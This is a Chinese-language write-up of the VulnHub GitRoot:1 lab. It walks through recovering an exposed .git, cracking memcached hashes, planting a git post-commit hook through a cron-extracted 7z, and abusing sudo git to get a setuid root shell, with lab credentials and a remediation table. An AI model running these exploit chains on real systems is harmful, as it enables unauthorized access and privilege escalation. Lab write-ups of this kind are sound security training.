# GitRoot:1 — VulnHub Writeup

- 靶機 / Target: GitRoot:1 (VulnHub, by RecursiveNULL；`GitRoot.ova`, MD5 `0d7910629ab3b59fbd5c267d7152fd0a`)
- 類型: Boot-to-Root，中階（主題：git 歷史外洩、memcached、連鎖提權）
- 報告日期: 2026-12

---

## 0. 摘要 (Summary)

本報告記錄對 GitRoot:1 靶機的滲透測試全程，攻擊鏈如下：

1. **掃描**：netdiscover 找 IP、nmap 掃服務（SSH 22、HTTP 80、memcached 11211）
2. **Web 與虛擬主機列舉**：首頁洩漏網域 `gitroot.vuln` → gobuster 爆 vhost → 找到 `repo.gitroot.vuln`，且暴露 `/.git`
3. **還原 `/.git` 取得憑證**：GitTools 還原原始碼 → 從 git 歷史挖出 memcached 的 SASL 憑證
4. **掠奪 memcached**：用 SASL 登入 dump 出三組密碼 SHA1 雜湊 → rockyou 破解出 pablo 密碼
5. **取得立足點**：SSH 以 pablo 登入 → 拿到 `user.txt`
6. **提權 pablo → beth**：`/opt/auth` 的 git 歷史殘留 `strcmp()` 明文密碼
7. **提權 beth → jen**：丟一個夾帶 `post-commit` hook 的 7z，jen 的 cron 解壓後以 jen 身分執行 → 偷到 `.viminfo`，其 vim 搜尋歷史洩漏 jen 密碼
8. **提權 jen → root**：`sudo git`（GTFOBins）執行任意命令 → 拿到 `root.txt`

最終取得 user flag 與 root flag 兩個 flag。

> 這台的主軸是「**git 的每個環節都可能洩密或變成執行點**」：`/.git` 外洩、歷史殘留明文、hooks 可被植入、`sudo git` 等於 `sudo shell`。一條鏈走下來剛好把 git 的四種風險全踩一遍。

---

## 1. 環境設定 (Environment Setup)

| 類別 | 設定 |
|---|---|
| Hypervisor | 原定 VirtualBox；因 Secure Boot 擋下未簽章模組，改用 QEMU/KVM + libvirt |
| 攻擊端 | Kali 工具鏈（跑在 Ubuntu 24.04 主機上） |
| 靶機 | GitRoot:1（`GitRoot.ova`，VirtualBox 6.1.8 匯出） |
| 網路 | libvirt 預設 NAT（`virbr0`，dnsmasq 發 DHCP） |
| 攻擊端 IP | `192.168.122.1` |
| 靶機 IP | `192.168.122.243` |

### 1.1 驗證與匯入 appliance
指令：
```bash
# 先驗 MD5，確認 OVA 沒被竄改
md5sum GitRoot.ova
# 0d7910629ab3b59fbd5c267d7152fd0a  GitRoot.ova

# 解開 OVA（= tar），得到 OVF 描述檔與 VMDK 磁碟
tar xf GitRoot.ova            # → GitRoot.ovf + GitRoot-disk001.vmdk

# 把 VMDK 轉成 qcow2，匯入 libvirt 預設 NAT 網路
sudo qemu-img convert -p -f vmdk -O qcow2 GitRoot-disk001.vmdk /var/lib/libvirt/images/gitroot.qcow2
sudo virt-install --name gitroot --memory 1024 --vcpus 1 --cpu host-passthrough \
  --disk path=/var/lib/libvirt/images/gitroot.qcow2,format=qcow2,bus=sata --import \
  --osinfo detect=on,require=off --network network=default,model=e1000 \
  --graphics vnc,listen=127.0.0.1 --noautoconsole
```

> ### 疑問：為什麼不直接用 VirtualBox？本機主機開了 **UEFI Secure Boot**，而 VirtualBox 的核心模組 `vboxdrv` 沒有被主機信任的金鑰簽章，載入時被拒絕：<br> `modprobe: ERROR: could not insert 'vboxdrv': Key was rejected by service`（`mokutil --test-key` 顯示該金鑰 `is not enrolled`）。<br>要讓它過，得「註冊 MOK（Machine Owner Key）」或「關掉 Secure Boot」，兩者都需要實體進 BIOS 操作。<br> **解法**：改用 QEMU/KVM。KVM 的核心模組是隨核心內建、由發行商（Canonical）簽章的，在 Secure Boot 下可正常載入，不必動 BIOS。

### 1.2 修正靶機拿不到 IP 的問題
靶機開機後 console 顯示 `IP ADDRESS IS 127.0.0.1`，拿不到 DHCP。原因與修法：

```
# 靶機的 /etc/network/interfaces 把 DHCP 綁死在 enp0s3（VirtualBox 的網卡名）。
# 換到 QEMU/i440fx 後網卡變成 ens3，於是那條 DHCP 設定對不到介面，網路起不來。
#
# 修法：離線掛載 qcow2（qemu-nbd），寫一個 systemd .link 檔，用 MAC 把網卡
# 強制改名回 enp0s3，讓 interfaces 的設定能對上。

/etc/systemd/network/10-enp0s3.link
[Match]
MACAddress=52:54:00:37:d8:0a
[Link]
Name=enp0s3
```

指令：
```bash
# 改完重開靶機，確認它拿到 DHCP 租約
sudo virsh net-dhcp-leases default
#  52:54:00:37:d8:0a  ipv4  192.168.122.243/24  GitRoot
```

> ### 疑問：為什麼換 hypervisor 網卡名會變？Linux 的「可預測網卡名稱（Predictable Network Interface Names）」是依**硬體位置/韌體資訊**推出來的。VirtualBox 與 QEMU 模擬的晶片組與 PCI 拓撲不同，推出來的名字就不同（`enp0s3` vs `ens3`）。靶機作者把設定寫死在特定名字上，換環境就壞了——這也是搬移 VM 常見的雷。

---

## 2. 網路掃描 (Network Scanning)

### 2.1 找出靶機 IP (netdiscover)
指令：
```bash
# 掃同網段上活著的主機
sudo netdiscover -i virbr0 -r 192.168.122.0/24 -P -N
```
輸出：
```text
192.168.122.243   52:54:00:37:d8:0a   1   60   Unknown vendor
```

#### 靶機 IP：`192.168.122.243`

### 2.2 Port / 服務掃描 (nmap)
指令：
```bash
# -A 開啟 OS/版本/腳本偵測，-p- 掃全部 65535 埠
nmap -A -p- -T4 192.168.122.243 -oN nmap.txt
```
輸出：
```text
PORT      STATE SERVICE   VERSION
22/tcp    open  ssh       OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
80/tcp    open  http      Apache httpd 2.4.38 ((Debian))
|_http-title: Hey Jen
11211/tcp open  memcache?
Service Info: OS: Linux
```

### 開放服務分析

| Port | 服務 | 用途 / 下手點 |
|---|---|---|
| 22 | SSH (OpenSSH 7.9p1) | 最後各使用者登入用 |
| 80 | HTTP (Apache 2.4.38，標題 "Hey Jen") | Web 列舉起點 ⭐ |
| 11211 | memcached | 後面用來 dump 密碼雜湊；注意是否對外、是否要認證 |

**觀察**：標題「Hey Jen」與後面出現的使用者 jen 呼應；memcached（11211）直接對外開放是個醒目的暴露面，先記著。

> ### memcached 是什麼？為什麼開在外面危險？memcached 是把資料放在記憶體裡的「快取」服務，網站常拿它暫存查詢結果、session 等，追求的是「快」。<br>它**預設沒有認證、也不該被放到公開網路**。一旦對外，任何人都能連上去讀寫快取內容；歷史上更被大量濫用於 UDP 反射放大 DDoS。<br>這台雖然有設 SASL 認證（見第 5 章），但「埠口對外可達」本身就是設計上的風險。

#### <span style="color:#e67e22">關鍵漏洞</span>：memcached（11211）對攻擊端可達。快取服務應只綁定 `127.0.0.1` 或內網，並擋在防火牆後，不該出現在對外掃描結果裡。

---

## 3. Web 與虛擬主機列舉 (Web & Vhost Enumeration)

![網路、服務與 vhost 關係](images/vhost_map.png)

### 3.1 首頁偵察
指令：
```bash
curl -s http://192.168.122.243/
```
輸出：
```text
<p> Hey Jen, just installed wordpress over at wp.gitroot.vuln <br> please go check it out! <p>
```

首頁以「給 Jen 的留言」洩漏了一個子網域 `wp.gitroot.vuln`，據此推出基底網域為 **`gitroot.vuln`**。

### 3.2 設定 hosts 並爆虛擬主機 (gobuster vhost)
指令：
```bash
# 讓這些網域都解析到靶機 IP（virtual host 是靠 Host 標頭分站的）
echo "192.168.122.243 gitroot.vuln wp.gitroot.vuln repo.gitroot.vuln" | sudo tee -a /etc/hosts

# 以字典爆 vhost，找出還有哪些子網域存在
gobuster vhost -u http://gitroot.vuln --domain gitroot.vuln --append-domain \
  -w /usr/share/dirb/wordlists/big.txt -t 50 -q
```
輸出：
```text
Found: repo.gitroot.vuln  Status: 200 [Size: 438]
Found: wp.gitroot.vuln    Status: 200 [Size: 10697]
```

> ### 疑問：什麼是虛擬主機 (vhost)？為什麼要爆它？一台伺服器、同一個 IP，可以靠 HTTP 的 **`Host` 標頭**同時服務很多個網站（`wp.`、`repo.`…）。你用 IP 直接連只會看到預設站，看不到其他「隱藏的」子站。<br> **vhost 爆破**就是拿字典一個個改 `Host` 標頭去問伺服器「有沒有這個子站？」，藉回應大小/狀態碼的差異找出沒公開連結的站台——這裡就挖出了關鍵的 `repo.gitroot.vuln`。

### 3.3 偵察 repo.gitroot.vuln
指令：
```bash
curl -s http://repo.gitroot.vuln/
```
輸出：
```text
Welcome to our code storage area ...
Feel free to search our code base at get.php or set code in set.php
```

這是一個「程式碼倉儲」小站，前端是 `get.php` / `set.php`（其實是 memcached 的操作介面）。再測它有沒有把 `.git` 放出來：指令：
```bash
curl -s http://repo.gitroot.vuln/.git/HEAD
```
輸出：
```text
ref: refs/heads/master
```

`.git/HEAD` 讀得到 → 整個 `.git` 版控目錄被連同網站一起部署、對外可讀。

#### <span style="color:#e67e22">關鍵漏洞</span>：Web 根目錄暴露 `/.git`。這等於把整份原始碼與**完整修改歷史**公開，攻擊者可離線還原出所有檔案的每一個版本。

---

## 4. 還原 `/.git` 並取得憑證 (Dump `/.git` & Recover Credentials)

### 4.1 用 GitTools 還原 repo
指令：
```bash
# gitdumper 會把對外可讀的 .git 物件逐一抓回本機
git clone https://github.com/internetwache/GitTools.git
bash GitTools/Dumper/gitdumper.sh http://repo.gitroot.vuln/.git/ loot/repo_git

# 還原工作區檔案，並看歷史
cd loot/repo_git && git checkout -- .
git log --all --oneline
```
輸出：
```text
a4e7f08 added some important stuff
e4e93b4 I need help
...
```

還原出的檔案：`get.php`、`set.php`、`stats.php`、`index.php`、`pablo_HELP.txt`，以及一個 **SHA256 命名**的檔案，內容是三個 memcached 的 key 名稱：
```text
pablo_S3cret_P@ss
beth_S3cret_P@ss
jen_S3cret_P@ss
```

### 4.2 從 git 歷史挖出 SASL 憑證
目前 commit 版本的 PHP 已把帳密「消毒」成佔位字串 `setSaslAuthData("USERNAME","PASSWORD")`，但 **git 歷史**還留著真正的值：指令：
```bash
git log --all -p -- get.php set.php | grep -i setSaslAuthData
```
輸出：
```text
-  $gitmem->setSaslAuthData("pablo@gitroot", "ihjedpvqfe");
```

#### memcached SASL 憑證：`pablo@gitroot` / `ihjedpvqfe`

> ### 疑問：程式碼都把密碼改成 PASSWORD 了，為什麼還會外洩？git 的本質是「**記錄每一次改動**」。你把密碼從 `ihjedpvqfe` 改成 `PASSWORD` 再 commit，只是「新增了一個把它蓋掉的版本」，**舊版本連同舊密碼仍完整保留在歷史裡**（`git log -p`、`git show <舊commit>` 都看得到）。<br>所以「事後消毒原始碼」對已經 commit 進去的機密毫無用處——正確做法是**輪替（換掉）那組憑證**，並用 `git filter-repo` / BFG 重寫歷史把它徹底移除。

#### <span style="color:#e67e22">關鍵漏洞</span>：機密被 commit 進 git 歷史。即使最新版已移除，歷史中的舊值仍可被完整還原。

---

## 5. 掠奪 memcached → SHA1 雜湊 → 破解 pablo (Loot memcached)

### 5.1 為什麼要寫腳本，不能直接列舉？
這台的 memcached（1.5.x）**強制 SASL 認證**，且 `cachedump`（列出所有 key 的除錯指令）已被停用，所以**無法列舉**有哪些 key。但第 4 章還原出的檔案已經給了我們 key 名稱，於是直接「指名拿取」即可。

`scripts/memcached_dump.py` 以 memcached 的**二進位協定 + SASL PLAIN** 登入，再逐一 `get` 那三個 key，取回的值是密碼的 SHA1 雜湊：指令：
```bash
python3 scripts/memcached_dump.py 192.168.122.243
```
輸出：
```text
pablo_S3cret_P@ss => 9ebc63a534f8a854941bbbabdf92325fcd2d2e29
beth_S3cret_P@ss  => c6ded2c7fc7281cefb3a2373005d91eb1f32830e
jen_S3cret_P@ss   => 6930002a9efc93e8bce7bfc48fb09320eb154e4b
```

### 5.2 破解 SHA1（rockyou）
指令：
```bash
# 對每個字典字做 SHA1，比對目標雜湊
python3 scripts/crack_sha1.py rockyou.txt
```
輸出：
```text
pablo = mastergitar
```

三組裡只有 **pablo** 的雜湊落在 rockyou 字典內（beth、jen 的密碼會在後面的鏈節另外取得，不靠字典）。

#### pablo：`mastergitar`

> ### 疑問：raw SHA1 存密碼有什麼問題？這裡的雜湊是「**未加鹽（unsalted）的 raw SHA1**」，有兩個致命點：<br>
> - **沒有鹽**：相同密碼永遠得到相同雜湊，可直接比對字典/彩虹表，也看得出誰和誰同密碼。<br>
> - **速度太快**：SHA1 設計成「算得快」，GPU 一秒可試數十億個，弱密碼瞬間被爆。<br>存密碼應使用**慢雜湊**（bcrypt / scrypt / Argon2）並加鹽，讓每次嘗試的成本高到無法大量暴力破解。

#### <span style="color:#e67e22">關鍵漏洞</span>：以未加鹽的 raw SHA1 儲存密碼 + 使用字典內的弱密碼，導致離線破解可行。

---

## 6. 取得立足點 — user.txt (Initial Foothold)

用破出的 pablo 密碼 SSH 登入：指令：
```bash
sshpass -p 'mastergitar' ssh pablo@192.168.122.243 'id; cat /home/pablo/user.txt'
```
輸出：
```text
uid=1000(pablo) gid=1000(pablo) groups=1000(pablo)
8a81007ea736a2b8a72a624672c375f9ac707b5e
```

#### 第一個 flag → `user.txt = 8a81007ea736a2b8a72a624672c375f9ac707b5e`

> #### 這個 flag 代表什麼boot-to-root CTF 裡：
> - **user.txt** = 證明拿到一般使用者層級存取（第一階段攻破）
> - **root.txt** = 證明拿到完整 root（最終目標）

---

## 7. 權限提升：pablo → beth (git 歷史殘留密碼)

### 7.1 尋找可疑的 git repo
指令：
```bash
find / -name .git -type d 2>/dev/null
```
輸出：
```text
/opt/auth/.git        # 擁有者是 beth
```

`/opt/auth` 是一個 C 專案，`main.c` 裡有個用 `strcmp()` 比對的密碼檢查，但目前版本已被消毒成 `"PASSWORD"`。這個 repo 有約 **199 個 `dev-N` 分支/commit**。

### 7.2 掃遍所有物件，撈出真正的密碼
指令：
```bash
# 列出所有 git 物件，逐一 cat-file，撈出含 strcmp(pass 的那行，排除被消毒的 PASSWORD
for o in $(git rev-list --all --objects | awk '{print $1}'); do
  git cat-file -p "$o" 2>/dev/null | grep 'strcmp(pass'
done | grep -v PASSWORD | sort -u
```
輸出：
```text
if (strcmp(pass, "r3vpdmspqdb") == 0 ){
```

登入 beth：指令：
```bash
sshpass -p 'r3vpdmspqdb' ssh beth@192.168.122.243 'id'
```
輸出：
```text
uid=1001(beth) gid=1001(beth) groups=1001(beth)
```

#### beth：`r3vpdmspqdb`

#### <span style="color:#e67e22">關鍵漏洞</span>：又一次「git 歷史殘留明文密碼」。把密碼硬寫在原始碼、再靠事後消毒掩蓋，歷史物件仍可被 `git cat-file` 全數取回。

---

## 8. 權限提升：beth → jen (7z 夾帶 post-commit hook)

### 8.1 找到 jen 的 cron
jen 有一個每分鐘執行的 cron，會把丟進她**全域可寫**目錄 `~/public/repos/` 的 7z 檔解壓進一個 git repo 並 commit。腳本 `/home/jen/private/add.sh`（事後以 root 讀得）內容：
```bash
# jen crontab:  * * * * * /home/jen/private/add.sh
rm -rf /home/jen/private/repo/.git/
cd /home/jen/private/repo/
git init
7za x -aos -o/home/jen/private/repo/ ~jen/public/repos/*
git add .
git commit --allow-empty -m "Thanks beth!"
rm -f /home/jen/public/repos/*
```

### 8.2 漏洞點：壓縮檔被解壓「覆蓋」到剛建好的 repo 上
關鍵在於 `7za x` 把壓縮檔解到**剛 `git init` 出來的 repo 目錄**。如果壓縮檔本身帶了 `.git/hooks/post-commit`，就會覆蓋進去；接著那行 `git commit` 一跑，**就會以 jen 的身分執行這個 hook**。

```text
beth 丟入 evil.7z（內含 .git/hooks/post-commit）
          ↓  (每分鐘 cron，身分 = jen)
git init                      ← 建立全新 repo
7za x -aos evil.7z            ← 把 .git/hooks/post-commit 覆蓋進去 ★
git add . ; git commit        ← commit 觸發 post-commit hook
          ↓
post-commit 以 jen 身分執行 → 我們的程式碼跑起來了
```

![beth → jen：7z post-commit hook 機制](images/beth_to_jen_7z.png)

> ### 疑問：為什麼「解壓一個壓縮檔」會變成執行程式碼？解壓本身不會執行；**真正執行的是後面那行 `git commit`**。<br> git 有「hooks」機制：在特定事件（如 commit 完成＝`post-commit`）會自動執行 `.git/hooks/` 下對應名稱的腳本。平常這是開發者自己的自動化（跑測試、通知…）。<br>這裡的漏洞是：解壓的來源不受信任、又正好解到帶 `.git/` 的位置，於是攻擊者能「塞一個自己的 hook 進去」，讓隨後由 jen 執行的 `git commit` 幫忙跑它。

### 8.3 以 beth 身分建檔並投放
用 `scripts/beth_to_jen_7z.sh`（核心步驟如下）：指令：
```bash
mkdir -p /tmp/x/.git/hooks
cat > /tmp/x/.git/hooks/post-commit <<'H'
#!/bin/bash
id > /tmp/jen_proof 2>&1
cp /home/jen/.viminfo /tmp/jen_viminfo 2>/dev/null
chmod 644 /tmp/jen_proof /tmp/jen_viminfo
H
chmod +x /tmp/x/.git/hooks/post-commit
( cd /tmp/x && 7za a -r /tmp/evil.7z .git )
cp /tmp/evil.7z /home/jen/public/repos/evil.7z    # 等最多 60 秒讓 cron 觸發
```

### 8.4 收成：hook 以 jen 身分執行，偷出 .viminfo
指令：
```bash
cat /tmp/jen_proof
```
輸出：
```text
uid=1003(jen) gid=1003(jen) groups=1003(jen)
```

hook 順手複製了 jen 的 `~/.viminfo`，其 vim **搜尋字串歷史**洩漏了 jen 的密碼：指令：
```bash
grep -A2 'Search String' /tmp/jen_viminfo
```
輸出：
```text
# Search String History (newest to oldest):
?/binzpbeocnexoe
```

因為 `sshd_config` 設了 `PubkeyAuthentication no`，改用密碼登入：指令：
```bash
sshpass -p 'binzpbeocnexoe' ssh jen@192.168.122.243 'id'
```
輸出：
```text
uid=1003(jen) gid=1003(jen) groups=1003(jen)
```

#### jen：`binzpbeocnexoe`

#### <span style="color:#e67e22">關鍵漏洞</span>：
- 高權限 cron 解壓「不受信任的壓縮檔」並進 git repo → 可被植入 hook 達成以他人身分執行程式碼（world-writable 投放目錄 + 特權排程 + 解壓未驗證內容）。
- `.viminfo` 留存了編輯/搜尋歷史，使用者曾把密碼貼進搜尋列，等於把密碼寫進檔案。

---

## 9. 權限提升：jen → root (sudo git) — root.txt

### 9.1 檢查 sudo 權限
指令：
```bash
echo binzpbeocnexoe | sudo -S -l
```
輸出：
```text
User jen may run the following commands on GitRoot:
    (ALL) /usr/bin/git
```

jen 可以用 root 跑 `git`。依 GTFOBins，`sudo git` 可被濫用成任意命令執行。

> ### 疑問：為什麼 `sudo git` 幾乎等於 `sudo bash`？很多「看起來人畜無害」的指令其實能跑外部程式，git 尤甚：<br>
> - **pager**：`git -p help ...` 會用 `less` 之類分頁器開內容，在分頁器裡打 `!/bin/sh` 就會以 root 開一個 shell。<br>
> - **editor**：`git config -e` 會啟動編輯器；把 `core.editor` 指成任意命令，git 就會以 root 執行它。<br>
> - **hooks**：commit 時會跑 `.git/hooks/` 的腳本。<br>只要一個指令能「叫出另一個程式」，把它交給 sudo 就等於把 root 交出去。這就是 **GTFOBins** 收錄的那類提權手法。

### 9.2 非互動式提權
互動式的標準路徑是 `sudo git -p help config` 然後輸入 `!/bin/sh`。這裡用 `core.editor`（`git config -e` 會以 root 啟動它）做成非互動式，用 `scripts/jen_to_root.sh`：指令：
```bash
PAY='cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash; cat /root/root.txt > /tmp/root_flag.txt; chmod 644 /tmp/root_flag.txt'
echo binzpbeocnexoe | sudo -S git -c "core.editor=sh -c '$PAY' #" config -e --global

# 用 root 留下的 setuid bash 取得 root 並讀 flag
/tmp/rootbash -p -c 'id; cat /root/root.txt'
```
輸出：
```text
uid=1003(jen) gid=1003(jen) euid=0(root)
734ae32be131cd0681f86c03858f4f587a3c69ce
```

#### 最終 flag → `root.txt = 734ae32be131cd0681f86c03858f4f587a3c69ce`

#### <span style="color:#e67e22">關鍵漏洞</span>：`sudo` 授權給功能過強的 `git`。git 可透過 pager / editor / hooks 執行外部程式，因此 `sudo git` 等同於給 root shell，違反最小權限原則。

---

## 10. 憑證 / flag 總表 (Credential & Flag Summary)

| 階段 | 憑證 / 值 | 來源 |
|---|---|---|
| memcached SASL | `pablo@gitroot : ihjedpvqfe` | repo.gitroot.vuln 的 git 歷史 |
| pablo (SSH) | `mastergitar` | memcached SHA1 `9ebc63a5…` → rockyou 破解 |
| beth (SSH) | `r3vpdmspqdb` | `/opt/auth` git 歷史 `strcmp()` |
| jen (SSH) | `binzpbeocnexoe` | jen `.viminfo` 搜尋歷史 |
| root | `sudo /usr/bin/git` → GTFOBins | — |
| **user.txt** | `8a81007ea736a2b8a72a624672c375f9ac707b5e` | /home/pablo |
| **root.txt** | `734ae32be131cd0681f86c03858f4f587a3c69ce` | /root |

---

## 11. 完整攻擊鏈流程圖 (Attack Chain)

![GitRoot:1 攻擊鏈](images/attack_chain.png)

<sub>流程圖；GitHub 亦會渲染下方 Mermaid 原始碼。</sub>

```mermaid
flowchart TD
    A["nmap：22 SSH / 80 HTTP / 11211 memcached"] --> B["Web 首頁洩漏網域 gitroot.vuln"]
    B --> C["gobuster vhost → repo.gitroot.vuln"]
    C --> D["repo 暴露 /.git → GitTools 還原原始碼"]
    D --> E["git 歷史挖出 memcached SASL 憑證<br/>pablo@gitroot / ihjedpvqfe"]
    E --> F["memcached SASL 登入 → dump 三組 SHA1 雜湊"]
    F --> G["rockyou 破解 → pablo：mastergitar"]
    G --> H["SSH 以 pablo 登入 → user.txt"]
    H --> I["/opt/auth git 歷史殘留 strcmp → beth：r3vpdmspqdb"]
    I --> J["丟入含 post-commit hook 的 7z<br/>jen 的 cron 解壓後以 jen 執行"]
    J --> K[".viminfo 搜尋歷史洩漏 → jen：binzpbeocnexoe"]
    K --> L["sudo git（GTFOBins）→ root"]
    L --> M["取得 root.txt"]
```

---

## 12. 修補建議 (Remediation)

| 弱點 | 修補建議 |
|---|---|
| Web 暴露 `/.git` | 禁止對外提供 `.git/`（Web server deny 規則）；部署用匯出乾淨檔案，不要把版控目錄放上線 |
| 機密進 git 歷史 | 立即**輪替**該憑證；用 `git filter-repo` / BFG 重寫歷史徹底移除；建立 pre-commit secret 掃描機制 |
| memcached 對外 + 弱認證 | 以 `-l` 綁定 `127.0.0.1`/內網、擋在防火牆後；以 `-S` 啟用 SASL 並用強密碼；官方明言不可對外 |
| 未加鹽 raw SHA1 存密碼 | 改用加鹽的慢雜湊（優先 Argon2id，或 bcrypt / scrypt / PBKDF2）；強制強密碼政策 |
| 特權 cron 解壓不受信任壓縮檔 | 不要在特權排程處理使用者可寫目錄的內容；解壓前驗證來源與路徑、禁止覆蓋 `.git/`；投放目錄不要 world-writable |
| git hooks 被植入 | 對外來 repo/壓縮檔以 `core.hooksPath` 指向受控目錄或停用 hooks；隔離解壓環境 |
| `.viminfo` / shell 歷史洩密 | 不要把密碼貼進編輯器/命令列；清理歷史檔；機密改用密碼管理器與環境變數 |
| `sudo git`（過寬 sudo） | 移除對 git 這類可執行外部程式之指令的 sudo 授權；遵循最小權限，必要時以嚴格包裝器限制子命令 |

---

## Reference (參考來源)

**靶機與工具**
- VulnHub: GitRoot:1（作者 RecursiveNULL，2020-06-03）— https://www.vulnhub.com/entry/gitroot-1,488/
- internetwache/GitTools（gitdumper / extractor）— https://github.com/internetwache/GitTools
- GTFOBins: git（`gtfobins.github.io` 現會轉址到 `.org`）— https://gtfobins.org/gtfobins/git/

**弱點與防禦（對應各章）**
- 暴露 `.git`：CWE-527 Exposure of Version-Control Repository — https://cwe.mitre.org/data/definitions/527.html
- git 歷史機密清除：GitHub Docs「Removing sensitive data」— https://docs.github.com/en/authentication/keeping-your-account-and-data-secure/removing-sensitive-data-from-a-repository ；git-filter-repo — https://github.com/newren/git-filter-repo ；BFG — https://rtyley.github.io/bfg-repo-cleaner/
- memcached 強化：SASLHowto — https://github.com/memcached/memcached/wiki/SASLHowto ；ConfiguringServer — https://github.com/memcached/memcached/wiki/ConfiguringServer
- 密碼儲存：OWASP Password Storage Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html ；CWE-759 無鹽雜湊 — https://cwe.mitre.org/data/definitions/759.html
- git hooks：Git 官方 githooks — https://git-scm.com/docs/githooks
- shell / 編輯器歷史洩密：MITRE ATT&CK T1552.003 — https://attack.mitre.org/techniques/T1552/003/
